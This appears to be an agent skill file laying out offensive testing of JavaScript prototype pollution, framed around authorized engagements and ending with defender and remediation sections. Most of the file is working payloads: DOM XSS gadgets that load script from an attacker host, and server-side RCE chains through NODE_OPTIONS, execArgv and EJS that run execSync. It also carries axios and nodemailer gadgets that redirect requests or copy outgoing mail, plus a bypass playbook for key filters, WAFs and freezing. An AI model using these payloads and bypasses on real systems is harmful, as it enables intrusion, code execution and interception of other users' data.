---
name: godmode-prototype-pollution
description: "JavaScript prototype pollution for authorized web and API testing: client-side (DOM) and server-side (Node.js) pollution via __proto__, constructor.prototype, merge/clone/path-set sinks, and YAML, multipart and property-path sources (React2Shell). Covers gadget hunting and impact chains: PP to DOM XSS, PP to server-side RCE (child_process/NODE_OPTIONS, require, version-pinned EJS/Pug/Handlebars gadgets), non-RCE library gadgets (axios, nodemailer), privilege escalation and query-arg injection, plus the Python class-pollution analogue. Tooling: DOM Invader v3 (client-side), PortSwigger Server-Side Prototype Pollution Scanner, Doyensec Gadgets Finder, ppmap, ppfuzz. Companion arsenal.md (sources + gadgets) and bypasses.md. Load when you see object merges, lodash merge/set, config/JSON import, or qs parsers reaching object keys."
version: "1.2.0"
last_verified: "2026-12-31"
category: web
surface: "Web application / API (JavaScript / Node.js)"
severity: critical
difficulty: advanced
triggers:
  - "prototype pollution"
  - "__proto__ injection"
  - "constructor prototype pollution"
  - "server-side prototype pollution"
  - "pp to rce"
  - "dom invader prototype pollution"
  - "lodash merge pollution"
  - "ppmap"
  - "react2shell"
  - "class pollution"
  - "multipart prototype pollution"
tags:
  - prototype-pollution
  - javascript
  - nodejs
  - web
  - rce
mitre:
  - T1190
  - T1059
cwe:
  - CWE-1321
  - CWE-915
owasp:
  - "A03:2021"
  - "A08:2021"
  - "A05:2025"
  - "A08:2025"
capec:
  - CAPEC-77
tools:
  - burp-suite
  - dom-invader
  - ppmap
  - ppfuzz
  - server-side-prototype-pollution-scanner
  - pp-gadgets-finder
  - interactsh
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-deserialization
  - godmode-sqli
  - godmode-access-control
  - godmode-rce
authorization: required
sources:
  - title: "PortSwigger Web Security Academy — Prototype pollution"
    url: "https://portswigger.net/web-security/prototype-pollution"
    kind: docs
  - title: "PortSwigger — Server-side prototype pollution"
    url: "https://portswigger.net/web-security/prototype-pollution/server-side"
    kind: docs
  - title: "Shcherbakov, Balliu, Staicu — Silent Spring: Prototype Pollution Leads to RCE in Node.js (USENIX Security 2023)"
    url: "https://www.usenix.org/conference/usenixsecurity23/presentation/shcherbakov"
    date: "2023-08"
    kind: research
  - title: "Cornelissen, Shcherbakov, Balliu — GHunter: Universal Prototype Pollution Gadgets in JavaScript Runtimes (USENIX Security 2024)"
    url: "https://www.usenix.org/conference/usenixsecurity24/presentation/cornelissen"
    date: "2024-08"
    kind: research
  - title: "GHunter full text (arXiv 2407.10812)"
    url: "https://arxiv.org/abs/2407.10812"
    date: "2024-07"
    kind: research
  - title: "Olivier Arteau — Prototype pollution attack (NorthSec 2018)"
    url: "https://github.com/HoLyVieR/prototype-pollution-nsec18/blob/master/paper/JavaScript_prototype_pollution_attack_in_NodeJS.pdf"
    date: "2018-05"
    kind: talk
  - title: "NVD — CVE-2023-26136 (tough-cookie prototype pollution)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2023-26136"
    date: "2023-07"
    kind: cve
  - title: "HackTricks — Prototype Pollution"
    url: "https://book.hacktricks.xyz/pentesting-web/deserialization/nodejs-proto-prototype-pollution"
    kind: research
  - title: "PayloadsAllTheThings — Prototype Pollution"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Prototype%20Pollution"
    kind: research
  - title: "BlackFan — client-side prototype pollution gadgets"
    url: "https://github.com/BlackFan/client-side-prototype-pollution"
    kind: research
  - title: "NVD — CVE-2025-25015 (Kibana prototype pollution via crafted file upload → code execution, CVSS 9.9)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-25015"
    date: "2025-03"
    kind: cve
  - title: "Shcherbakov, Moosbrugger, Balliu — Unveiling the Invisible: Detection and Evaluation of Prototype Pollution Gadgets with Dynamic Taint Analysis (Dasty, WWW 2024)"
    url: "https://dl.acm.org/doi/10.1145/3589334.3645579"
    date: "2024-05"
    kind: research
  - title: "PortSwigger — DOM Invader: client-side prototype pollution"
    url: "https://portswigger.net/burp/documentation/desktop/tools/dom-invader/prototype-pollution"
    kind: tool
  - title: "PortSwigger Research — DOM Invader v3 (custom pollution templates, DOM clobbering scan)"
    url: "https://portswigger.net/research/dom-invader-v3"
    date: "2026-12-11"
    kind: tool
  - title: "PortSwigger Research — Server-side prototype pollution: black-box detection without the DoS"
    url: "https://portswigger.net/research/server-side-prototype-pollution"
    date: "2023-02"
    kind: research
  - title: "PortSwigger — Server-Side Prototype Pollution Scanner (BApp)"
    url: "https://portswigger.net/blog/server-side-prototype-pollution-scanner"
    date: "2023-03"
    kind: tool
  - title: "Doyensec — Server-side prototype pollution Gadgets Finder"
    url: "https://blog.doyensec.com/2024/02/17/server-side-prototype-pollution-Gadgets-scanner.html"
    date: "2024-02-17"
    kind: tool
  - title: "React — Critical security vulnerability in React Server Components (CVE-2025-55182)"
    url: "https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components"
    date: "2025-12-03"
    kind: advisory
  - title: "NVD — CVE-2025-25014 (Kibana PP to code execution via ML and reporting endpoints)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-25014"
    date: "2025-05"
    kind: cve
  - title: "NVD — CVE-2025-64718 (js-yaml __proto__ merge)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-64718"
    date: "2025-11"
    kind: cve
  - title: "NVD — CVE-2024-33883 (ejs < 3.1.10 pollution protection)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2024-33883"
    date: "2024-04"
    kind: cve
  - title: "Pyrl — Python class pollution (IEEE S&P 2026)"
    url: "https://class-pollution.github.io/"
    date: "2026-05"
    kind: research
---

# Prototype Pollution — Offensive Testing Methodology

In JavaScript every object inherits from `Object.prototype`. If an attacker can set a property on that shared prototype — via a key called `__proto__`, `constructor`, or `prototype` reaching an unsafe merge/clone/path-set — the injected property appears on *every* object in the runtime that doesn't define it itself. Alone that is a logic bug; chained to a "gadget" (code that reads a property it expects to be undefined) it becomes DOM XSS on the client or remote code execution on the server. The exploit has two halves: find a **source** (a sink that writes attacker-controlled keys into a prototype) and find a **gadget** (code that later consumes the polluted property). You usually need both.

> **Authorization:** Server-side pollution persists across requests and can affect other users until the process restarts — it is effectively a stateful change to the running app. Test only within written scope, prefer non-destructive gadgets, and confirm RCE with an OAST callback before any command payload. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Find a source** — inject `__proto__[probe]=x` / `{"__proto__":{"probe":"x"}}` into query strings, URL fragments, and JSON bodies; look for the property leaking onto unrelated objects.
2. **Confirm pollution** — read back a canary property from a fresh object (client: `Object.prototype.probe` in console / a reflected default; server: a behavior change or reflected JSON key).
3. **Hunt gadgets** — find code that reads an undefined-by-default property you can now control (DOM sinks, template engines, child_process options, config flags).
4. **Chain to impact** — PP→XSS (client), PP→RCE / auth bypass / SQLi-arg (server).
5. **Prove safely** — benign `alert(document.domain)`-class PoC (client) or OAST callback (server); screenshot.
6. **Write up** the source, the gadget, the affected library/version, and remediation.

---

## Reconnaissance & Surface Mapping — Finding Sources

Classic vulnerable sink shapes (recursive merge, deep clone, property-path set, query parsing):

```text
# Vulnerable patterns to grep for (source review) or infer (black box)
merge(a, b)         _.merge / _.mergeWith / _.defaultsDeep (old lodash)
_.set(obj, path, v) / _.setWith / objectPath.set
Object.assign-recursive, deep-extend, deepmerge (unsafe versions)
JSON.parse(x) then merged into config/options
qs.parse(querystring)   // extended mode builds nested objects from a[b]=c
```

Injection vectors to try everywhere user input becomes object keys:

```text
# Query string (qs / express)
?__proto__[probe]=polluted
?__proto__.probe=polluted
?constructor[prototype][probe]=polluted
# URL fragment (client-side only — never leaves the browser)
#__proto__[probe]=polluted
# JSON body (server-side)
{"__proto__":{"probe":"polluted"}}
{"constructor":{"prototype":{"probe":"polluted"}}}
# Nested / array forms some parsers accept
{"a":{"__proto__":{"probe":"polluted"}}}
# YAML bodies/uploads (js-yaml < 4.1.1 / < 3.14.2, CVE-2025-64718): a << merge key carrying __proto__
# multipart field names (parse-nested-form-data CVE-2026-45302, AdonisJS CVE-2026-25754):
#   name="__proto__[probe]"   name="a.__proto__.probe"
# property-path / reference resolvers ($ref, a.b.c, a:b:c): __proto__ and constructor segments
#   (React2Shell CVE-2025-55182 walked "$1:__proto__:then" and "$1:constructor:constructor")
```

`__proto__` is the direct route; `constructor.prototype` is the fallback when the app strips `__proto__` as a key but not the `constructor`/`prototype` traversal.

---

## Detection & Triage

### Client-side (DOM) — confirm in the console

```javascript
// 1. inject via query/fragment:  ?__proto__[probe]=polluted
// 2. read back on a brand-new object — if it inherits your key, prototype is polluted
Object.prototype.probe        // -> "polluted"  == CONFIRMED
({}).probe                    // -> "polluted"
// 3. DOM Invader (Burp browser) automates source discovery + gadget scan — enable it and reload
```

Decision tree:

```text
After injecting __proto__[probe]=x →
  ├─ ({}).probe === "x"                     → client-side PP confirmed → hunt DOM/script gadgets
  ├─ server reflects/behaves on "probe"     → server-side PP → hunt server gadgets (see below)
  ├─ only __proto__ stripped, constructor works → use constructor[prototype][probe]
  └─ nothing                                → not a PP source here; re-map
```

### Server-side — detection is indirect (no console)

Server-side PP has no DOM to inspect. Use these probes (PortSwigger's methodology):

```text
# A. Status-code / behavior oracle: pollute a property Express/body-parser reads
{"__proto__":{"status":510}}          # some stacks reflect polluted numeric props into responses
{"__proto__":{"json spaces":10}}      # Express: pollutes JSON.stringify indent → whitespace appears in JSON responses (strong oracle)
# B. Reflected-property oracle: pollute a key that gets spread into a JSON response
{"__proto__":{"canary":"ppcanary"}}   # look for "canary":"ppcanary" appearing on unrelated response objects
# C. Error oracle: pollute a property that changes parsing/validation and watch for new errors
```

The `json spaces` trick is a clean oracle on older Express: pollute it and JSON responses gain indentation (read the Raw tab, the pretty view hides it). PortSwigger notes it was fixed in Express 4.17.4, so no change on a modern Express is not a negative. Other non-destructive oracles from PortSwigger's research:

```text
{"__proto__":{"status":555}}      # must be 400-599; then send a MALFORMED JSON body so http-errors uses it
{"__proto__":{"content-type":"application/json; charset=utf-7"}}   # then a reflected "+AGYAbwBv-" decodes to "foo"
{"__proto__":{"exposedHeaders":["ppcanary"]}}                      # cors module: appears in Access-Control-Expose-Headers
{"__proto__":{"head":true}}                                        # OPTIONS: HEAD disappears from Allow
```

Automate with PortSwigger's **Server-Side Prototype Pollution Scanner** BApp (it also sends follow-ups to neutralise the property) and Doyensec's **Prototype Pollution Gadgets Finder** (OOB library gadgets with a "null payload" clean-up). DOM Invader is client-side only.

---

## Exploitation

### Client-side: PP → DOM XSS

Pollute a property that a script/library reads into a dangerous sink. Gadgets are library-specific (see BlackFan's catalog):

```text
# jQuery (old) — pollute a config read by $.get/$() or html()
?__proto__[context]=...  ?__proto__[div][0]=...
# Common HTML-sink gadgets (library-dependent)
?__proto__[src]=data:,alert(document.domain)
?__proto__[hitCallback]=alert(document.domain)        // Google Analytics gadget
?__proto__[sanitize]=false                            // disable a sanitizer, then land stored/reflected HTML
# Script-src injection gadgets (various loaders)
?__proto__[url]=//attacker/x.js   ?__proto__[baseURL]=//attacker
```

Method: confirm pollution → use DOM Invader's gadget scan (v3, Burp 2026.12.2+, pollutes the properties a page reads in hidden frames and reports the sink with an exploit; add a custom pollution template for non-standard parser syntax), or test known gadgets for the libraries you fingerprinted → land JS execution (`alert(document.domain)` as the safe PoC). Pollution via URL fragment (`#__proto__[...]`) is attractive because the payload never hits the server (stealthier, and works even when the server sanitizes).

### Server-side: PP → RCE

The highest-impact chains (Silent Spring, USENIX '23) pollute an option that Node reads when spawning a child process or resolving code:

```text
# OAST detection first (PortSwigger): a later child-process spawn makes the inspector resolve your host
{"__proto__":{"argv0":"node","shell":"node","NODE_OPTIONS":"--inspect=<id>.oastify.com\"\".oastify\"\".com"}}
# fork() + NODE_OPTIONS loads the polluted argv0 as JS (HackTricks PP-to-RCE)
{"__proto__":{"NODE_OPTIONS":"--require /proc/self/cmdline","argv0":"console.log(require(\"child_process\").execSync(\"nslookup <id>.oast.site\").toString())//"}}
# same idea via environ: needs the env key holding the JS line
{"__proto__":{"NODE_OPTIONS":"--require /proc/self/environ","env":{"EVIL":"console.log(require(\"child_process\").execSync(\"nslookup <id>.oast.site\").toString())//"}}}
# fork() execArgv and execSync shell+input (PortSwigger Academy)
{"__proto__":{"execArgv":["--eval=require('child_process').execSync('nslookup <id>.oast.site')"]}}
{"__proto__":{"shell":"vim","input":":! nslookup <id>.oast.site\n"}}
```

Version note: HackTricks reports that Node switched child_process default options to a frozen empty object (present from about v18.4.0), so `spawn`/`spawnSync` gadgets only work where the app passes its own options object; `fork` and `exec*` paths remain the usual route.

```text
# Template-engine gadgets are version-pinned:
# EJS outputFunctionName: ejs < 3.1.7 only (identifier-validated after CVE-2022-29078)
{"__proto__":{"outputFunctionName":"x;process.mainModule.require('child_process').execSync('nslookup <id>.oast.site');//"}}
# EJS escapeFunction + client:true: ejs < 3.1.10. From 3.1.10 (CVE-2024-33883 fix) EJS copies only OWN
#   options into a null-prototype object, so Object.prototype pollution no longer reaches them.
# Pug AST gadget (posix): {"__proto__.block":{"type":"Text","line":"<expr>"}} via an unflatten-style source;
#   check the target's pug version for the numeric line check added around 3.0.3.
# Handlebars (old) AST gadget and lodash _.template sourceURL: see arsenal.md
```

Always confirm with an OAST callback (`nslookup <id>.oast.site`) before any real command. Gadget availability depends on exact framework + version — use Silent Spring / GHunter findings and the server-side gadget scanner to enumerate what's reachable in the target runtime.

### Server-side: PP → SSRF / data interception (non-RCE library gadgets)

When no RCE gadget is reachable, library options still give high-impact out-of-band proof (Doyensec, 2024-02-17):

```text
{"__proto__":{"baseURL":"https://<id>.oast.site"}}                       # axios: later relative requests go to you
{"__proto__":{"proxy":{"protocol":"http","host":"<id>.oast.site","port":80}}}  # axios traffic via your proxy
{"__proto__":{"bcc":"pp@<id>.oast.site"}}                                # nodemailer: silent copy of outgoing mail
# clean up after the hit with a null payload, e.g. {"__proto__":{"baseURL":{}}}
```

axios `toFormData` also honoured inherited serialization options (CVE-2026-101909, axios 0.28.0-<0.34.0 and 1.15.1-<1.20.0).

### Prototype-chain traversal in deserializers (React2Shell)

CVE-2025-55182 (React Server Components 19.0.0, 19.1.0-19.1.1, 19.2.0; pre-auth RCE) is the read-side version of the bug class: the Flight decoder resolved colon-separated reference paths such as `$1:__proto__:then` and `$1:constructor:constructor` without own-property checks, reaching `Function`. Nothing is merged; the parser simply walks the prototype chain. Probe any endpoint that resolves user-supplied property paths (`$ref`, `a.b.c`, `a:b:c`) with `__proto__` and `constructor` segments. Fixed in 19.0.1 / 19.1.2 / 19.2.1; see `godmode-nextjs-rsc` and `godmode-deserialization`.

### Adjacent: Python class pollution

Recursive merge or `setattr` over attacker keys walks `__class__` / `__init__` / `__globals__` in Python (django-unicorn CVE-2025-24370, DeepDiff CVE-2025-58367, Pyrl research). Probes and details: [arsenal](arsenal.md) section 8.

### Server-side: PP → auth bypass / logic / injection

```text
# Privilege / flag gadgets — grant a capability the code checks truthily
{"__proto__":{"isAdmin":true}}   {"__proto__":{"role":"admin"}}   {"__proto__":{"authenticated":true}}
# Pollute a property that becomes a query fragment / command arg → SQLi / argument injection
{"__proto__":{"sort":"id; DROP..."}}       # only where the polluted key reaches a query builder
```

These work when application code reads a property it assumes is absent/false for normal users. Map the app's authz checks (`godmode-access-control`) to find truthy-flag gadgets.

---

## Payload Arsenal

Curated source + gadget set below. The **exhaustive arsenal** — every source vector form, the full client-side gadget catalog (jQuery/sanitizers/loaders/analytics), the full server-side gadget set (child_process, EJS/Pug/Handlebars/Lodash templates, `require`, `NODE_OPTIONS`, flags), and the detection-oracle list — is in [`arsenal.md`](arsenal.md).

### Source injection (try every vector; parsers differ)

```text
# Query string (qs/express extended mode builds nested objects)
?__proto__[probe]=polluted          ?__proto__.probe=polluted
?constructor[prototype][probe]=polluted
# JSON body (server-side)
{"__proto__":{"probe":"polluted"}}
{"constructor":{"prototype":{"probe":"polluted"}}}
{"a":{"__proto__":{"probe":"polluted"}}}      # recursive-wrapper some mergers still walk
# URL fragment (client-only, never leaves the browser — stealthy, skips server WAF)
#__proto__[probe]=polluted
```

### Confirm pollution (canary read)

```javascript
// client — read off a FRESH unrelated object, not the one you injected into
Object.prototype.probe     // "polluted" == confirmed
({}).probe                 // "polluted"
```
```text
# server black-box oracles
{"__proto__":{"json spaces":10}}   # Express <= 4.17.3: JSON responses gain indentation (read Raw)
{"__proto__":{"status":555}}       # 400-599, then send malformed JSON to see the polluted status
{"__proto__":{"canary":"ppcanary"}}# look for ppcanary appearing on unrelated response objects
```

### Client PP → DOM XSS gadgets (library-dependent)

```text
?__proto__[src]=data:,alert(document.domain)         # script-src loader gadget
?__proto__[hitCallback]=alert(document.domain)       # Google Analytics gadget
?__proto__[sanitize]=false                           # disable a sanitizer, then land HTML
?__proto__[ALLOWED_ATTR][0]=onerror&__proto__[ALLOWED_ATTR][1]=src   # DOMPurify <= 2.0.12 (BlackFan)
?__proto__[*][]=onload                               # sanitize-html allowedAttributes gadget (BlackFan)
?__proto__[url]=//attacker/x.js  ?__proto__[baseURL]=//attacker
```

### Server PP → RCE gadgets (confirm with OAST before any real command)

```text
# OAST detection, then fork()/exec gadgets (full published forms above and in arsenal.md)
{"__proto__":{"argv0":"node","shell":"node","NODE_OPTIONS":"--inspect=<id>.oastify.com\"\".oastify\"\".com"}}
{"__proto__":{"execArgv":["--eval=require('child_process').execSync('nslookup <id>.oast.site')"]}}
{"__proto__":{"shell":"vim","input":":! nslookup <id>.oast.site\n"}}
# EJS outputFunctionName (ejs < 3.1.7 only); escapeFunction+client (ejs < 3.1.10)
{"__proto__":{"outputFunctionName":"x;process.mainModule.require('child_process').execSync('nslookup <id>.oast.site');//"}}
```

Full per-library gadget tables, versions, and the reasoning for each live in [`arsenal.md`](arsenal.md).

---

## Current Techniques & Recent CVEs

Verify every CVE against NVD / the package advisory before citing it.

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2023-08 | **Silent Spring PP→RCE** — 8 exploitable RCEs + 11 universal Node runtime gadgets (child_process options, require); methodology for finding server-side sources via oracles | Node.js apps (NPM CLI, Parse Server, Rocket.Chat affected) | USENIX Security '23 — the canonical server-side PP→RCE research |
| 2025-03 | **CVE-2025-25015** — prototype pollution in Kibana reachable via a **crafted file upload** + crafted HTTP requests → code execution; Viewer role on 8.15.0–<8.17.1, narrower privileges on 8.17.1–8.17.2 | Kibana 8.15.0–<8.16.6 and 8.17.0–<8.17.3 | CVE record / Elastic ESA-2025-06, CVSS 9.9; cross-ref `godmode-file-upload` |
| 2025-05 | **CVE-2025-25014** — Kibana PP to code execution via crafted requests to ML and reporting endpoints | Kibana 8.3.0–<8.17.6, 8.18.0, 9.0.0 | CVE record (Elastic) |
| 2025-11 | **CVE-2025-64718** — js-yaml `__proto__` via merge changes the parsed document's prototype | js-yaml < 3.14.2, 4.0.0–<4.1.1 | YAML as a PP source |
| 2025-12 | **CVE-2025-55182 (React2Shell)** — RSC Flight decoder walks `__proto__` / `constructor` reference paths → pre-auth RCE | react-server-dom-* 19.0.0, 19.1.0–19.1.1, 19.2.0 | React advisory 2025-12-03; see `godmode-nextjs-rsc` |
| 2026-01 | **CVE-2025-13465** — lodash `_.unset` / `_.omit` crafted paths **delete** prototype methods (no overwrite) | lodash / lodash-es / lodash-amd 4.0.0–<4.17.23 | delete-only primitive: DoS or check removal |
| 2026-02 / 2026-06 | **Multipart sources** — AdonisJS multipart parsing (CVE-2026-25754, < 10.1.3 / < 11.0.0-next.9); parse-nested-form-data field names (CVE-2026-45302, < 1.0.1) | Node multipart parsers | test FormData field names, not just JSON |
| 2026-09 | **CVE-2026-101909** — axios `toFormData` honours inherited serialization options supplied by a separate pollution | axios 0.28.0–<0.34.0, 1.15.1–<1.20.0 | gadget, not a source |
| 2026-11 | **CVE-2026-121965** — parse-server dot-notation key in Cloud Code triggers / LiveQuery writes onto a process-wide built-in (DoS) | parse-server < 8.6.113, 9.0.0–<9.10.6-alpha.5 | report-only impact |
| 2024-05 | **Dasty** (Shcherbakov, Moosbrugger, Balliu, WWW 2024) — dynamic taint analysis over 1,269 server-side npm packages; ACE exploits for 49 (incl. `ejs`, `nodemailer`, `workerpool`); CVE-2023-31415 in Kibana | server-side Node packages | ACM WWW '24 / arXiv 2311.03919 |
| 2024-08 | **GHunter** (Cornelissen, Shcherbakov, Balliu, USENIX Security 2024) — taint tracking in the runtimes: 56 confirmed gadgets in Node.js and 67 in Deno (ACE, privilege escalation, path traversal). Its CVE, CVE-2023-31414, is a Kibana flaw where a `require` gadget fix was incomplete (code execution via Kibana YAML/env config) | Node.js / Deno runtime | USENIX Security '24; arXiv 2407.10812 |
| 2026-12 | **DOM Invader v3** — client-side PP gadget scan in hidden frames, 8 built-in plus custom pollution templates (query and hash), DOM clobbering scan, CSP/XFO-protected pages | client-side PP | PortSwigger Research 2026-12-11 |
| 2023-07 | **CVE-2023-26136** — prototype pollution in `tough-cookie` <4.1.3 (CookieJar with `rejectPublicSuffixes` disabled); fix uses `Object.create(null)` | apps bundling tough-cookie <4.1.3 | NVD / Snyk — common transitive dependency |
| 2023-02 | **Non-destructive server oracles** — `json spaces` (Express <= 4.17.3), `status` 400-599 + malformed body, UTF-7 `charset`, `exposedHeaders`, OPTIONS `head` | Express / Node stacks | PortSwigger server-side PP research |
| ongoing | **Fragment-only client PP** — deliver via `#__proto__[...]` so payload never reaches the server (bypasses server-side filters, stealthier) | SPA/DOM apps | PortSwigger / DOM Invader |

---

## Bypass Playbook

Each trick ties to the sanitizer it defeats. The fuller set (parser-specific quirks, Unicode/encoding variants, and defence-specific routes for `Object.freeze`/`--disable-proto`/null-prototype maps) is in [`bypasses.md`](bypasses.md).

| Defence in the way | Bypass |
|---|---|
| Blocks/strips the literal `__proto__` key | Traverse via `constructor.prototype`: `constructor[prototype][x]=y` / `{"constructor":{"prototype":{"x":"y"}}}` |
| Single-pass key removal | `__pro__proto__to__[x]=y` — removing one `__proto__` leaves a valid one |
| Blocks bracket notation | Try dot: `?__proto__.x=y` (and vice-versa — parsers differ) |
| Blocks the ASCII key | URL-encode underscores `?%5f%5fproto%5f%5f[x]=y`; unicode-escape in JSON `"\u005f\u005fproto\u005f\u005f"` |
| Recursive sanitizer only checks top level | Wrap one level deep: `{"a":{"__proto__":{"x":"y"}}}` — some mergers still walk in |
| Server-side WAF on the body | Deliver client-side via fragment `#__proto__[x]=y` — never reaches the server |
| `Object.freeze(Object.prototype)` | Target `constructor.prototype` of a *different* built-in that isn't frozen (`Array`, `Function`), or a gadget reading an own-property default; freeze alone is incomplete |
| Deno runtime or Node `--disable-proto` | No `__proto__` accessor; only the `constructor[prototype]` route remains |
| JSON keys filtered | Switch body format: multipart field names or YAML uploads, which many filters don't model |
| Non-standard client parser syntax | Add it as a DOM Invader v3 custom pollution template (e.g. `x[__proto__][property]=value`) |

```text
# Quick decision: __proto__ blocked?  -> constructor[prototype]  -> __pro__proto__to__  -> encoded key -> fragment
```

Filters that only block the exact `__proto__` key routinely miss `constructor.prototype` and recursive-wrapper forms. Validate against observed behavior.

---

## Proving Impact (Safe PoC)

- **Client:** `alert(document.domain)` (or `console.log`/DNS beacon in environments where alert is intrusive). Screenshot the execution and the source URL/fragment. Do not deface or exfiltrate real session data.
- **Server:** confirm the source with a benign canary (`json spaces` whitespace change or reflected `ppcanary`), then prove RCE with a single OAST `nslookup`/`curl` to your collaborator — not a destructive command. Note that server-side pollution persists until process restart; flag this and, where the RoE allows, restart or note the lingering state.
- Record the exact source payload, the gadget consumed, and the library+version so the fix is unambiguous.

---

## Detection / Defender View

- **In logs:** request parameters/bodies containing `__proto__`, `constructor`, `prototype` as keys; qs/JSON bodies with nested `__proto__`; sudden JSON response whitespace changes (the `json spaces` oracle); outbound DNS/HTTP right after a request that set prototype keys (RCE gadget callback); child-process spawns from the Node process with unexpected `shell`/`execArgv`.
- **Signatures/queries:** WAF rules matching `__proto__`/`constructor[prototype]` in keys; RASP that freezes `Object.prototype`; EDR on `node` → shell/`child_process` spawns; APM traces showing a template engine compiling with attacker-influenced options.
- **Hunt:** anomalous properties appearing on many object types at once; auth checks passing for accounts that shouldn't have a flag; errors referencing polluted built-in properties (`toString`, `hasOwnProperty` behaving oddly).

## Remediation

- **Block dangerous keys at the merge boundary:** reject/skip `__proto__`, `constructor`, `prototype` in any recursive merge/clone/path-set over untrusted input.
- **Use null-prototype objects** for maps of untrusted keys: `Object.create(null)` or `new Map()` instead of `{}`.
- **Freeze the prototype:** `Object.freeze(Object.prototype)` (and key built-ins) in the app bootstrap — prevents the write even if a sink is reached (test for compatibility).
- **Patch libraries:** update lodash, tough-cookie (≥4.1.3), qs, deep merge utilities to pollution-safe versions; prefer `structuredClone` and schema-validated parsers (`Ajv` with `additionalProperties:false`).
- **Node hardening:** run with `--disable-proto=delete` (or `=throw`) to neutralise the `__proto__` accessor (it leaves `constructor.prototype`); validate/allowlist JSON schemas on input.
- **Own-property reads:** use `Object.hasOwn(obj, k)` before reading optional flags, `for...of Object.keys()` instead of `for...in`, and explicit defaults (MDN prototype pollution guide).
- **Upgrade known sources and gadgets:** ejs >= 3.1.10, js-yaml >= 4.1.1 / 3.14.2, lodash >= 4.17.23, dset >= 3.1.4, axios >= 1.20.0 / 0.34.0, @fastify/busboy >= 3.2.1, RSC packages >= 19.0.1 / 19.1.2 / 19.2.1.
- **Remove gadgets' assumptions:** don't read config/option properties that silently default to undefined from objects built out of user input; set explicit, own-property defaults.

## Engagement Cheatsheet

```bash
# 1. source probe (client)        ?__proto__[probe]=polluted  -> console: ({}).probe
# 2. source probe (server)        {"__proto__":{"json spaces":10}} (Express <= 4.17.3) or status/charset/exposedHeaders oracles
# 3. constructor fallback         ?constructor[prototype][probe]=polluted
# 4. client gadget -> XSS         ?__proto__[src]=data:,alert(document.domain)   (DOM Invader to find gadgets)
# 5. server gadget -> RCE         {"__proto__":{"execArgv":["--eval=require('child_process').execSync('nslookup <id>.oast.site')"]}}
# 6. prove with alert()/OAST, screenshot, write up source+gadget+version
```

## Pitfalls & OPSEC

- **You need source AND gadget.** A confirmed pollution source with no reachable gadget is still reportable (logic/DoS) but isn't XSS/RCE — don't over-claim.
- **Server-side PP is stateful and noisy** — it changes the running process for everyone until restart; it can break the app (polluting `toString`, `then`, etc. causes crashes). Pollute specific, narrow properties, not broad ones, on production.
- **Fragment payloads are client-only** — `#__proto__[...]` never reaches the server, so it won't trigger server-side gadgets; pick the vector to match the target.
- **Gadgets are version-pinned** — a Silent Spring/GHunter gadget may be patched in the exact runtime you face; enumerate with the scanner rather than assuming.
- **False positives:** some apps legitimately echo a `probe` param; confirm by reading the key off an *unrelated* fresh object, not the one you injected into.
- **Cleanup:** note any lasting pollution in the report and restart the service if authorized to return it to a clean state. After an OOB hit, neutralise the key with a null payload (`{"__proto__":{"baseURL":{}}}`, Doyensec pattern).
- **Never pollute `NODE_OPTIONS` with `--inspect=0.0.0.0`** or any listener bound to all interfaces: it exposes a code-execution debugger on the client host. Use the OAST `--inspect=<id>.oastify.com` form, which only connects out.

## Key References

- CWE-1321 (Prototype Pollution), CWE-915; OWASP A03:2021 / A08:2021, A05:2025 Injection / A08:2025 Software or Data Integrity Failures; CAPEC-77; ATT&CK T1190, T1059.
- PortSwigger Web Security Academy — Prototype pollution (client + server-side) — https://portswigger.net/web-security/prototype-pollution
- Shcherbakov et al. — Silent Spring (USENIX Security 2023) — https://www.usenix.org/conference/usenixsecurity23/presentation/shcherbakov
- Cornelissen, Shcherbakov, Balliu — GHunter (USENIX Security 2024) — https://www.usenix.org/conference/usenixsecurity24/presentation/cornelissen ; arXiv https://arxiv.org/abs/2407.10812
- Olivier Arteau — Prototype pollution attack (NorthSec 2018) — https://github.com/HoLyVieR/prototype-pollution-nsec18
- CVE-2023-26136 (tough-cookie) — https://nvd.nist.gov/vuln/detail/CVE-2023-26136
- BlackFan — client-side PP gadgets — https://github.com/BlackFan/client-side-prototype-pollution ; PayloadsAllTheThings — https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Prototype%20Pollution ; HackTricks — https://book.hacktricks.xyz/pentesting-web/deserialization/nodejs-proto-prototype-pollution
- Shcherbakov, Moosbrugger, Balliu — Dasty (WWW 2024) — https://dl.acm.org/doi/10.1145/3589334.3645579 ; CVE-2025-25015 (Kibana PP→RCE) — https://nvd.nist.gov/vuln/detail/CVE-2025-25015
- PortSwigger Research — Server-side prototype pollution (2023-02) — https://portswigger.net/research/server-side-prototype-pollution ; Scanner BApp — https://portswigger.net/blog/server-side-prototype-pollution-scanner
- PortSwigger Research — DOM Invader v3 (2026-12-11) — https://portswigger.net/research/dom-invader-v3
- Doyensec — Gadgets Finder (2024-02-17) — https://blog.doyensec.com/2024/02/17/server-side-prototype-pollution-Gadgets-scanner.html
- React — CVE-2025-55182 advisory (2025-12-03) — https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components
- CVE-2025-25014 — https://nvd.nist.gov/vuln/detail/CVE-2025-25014 ; CVE-2025-64718 — https://nvd.nist.gov/vuln/detail/CVE-2025-64718 ; CVE-2024-33883 — https://nvd.nist.gov/vuln/detail/CVE-2024-33883
- Pyrl / Python class pollution — https://class-pollution.github.io/
- Companion files in this skill folder: [`arsenal.md`](arsenal.md) (full source + gadget set), [`bypasses.md`](bypasses.md) (full bypass set).
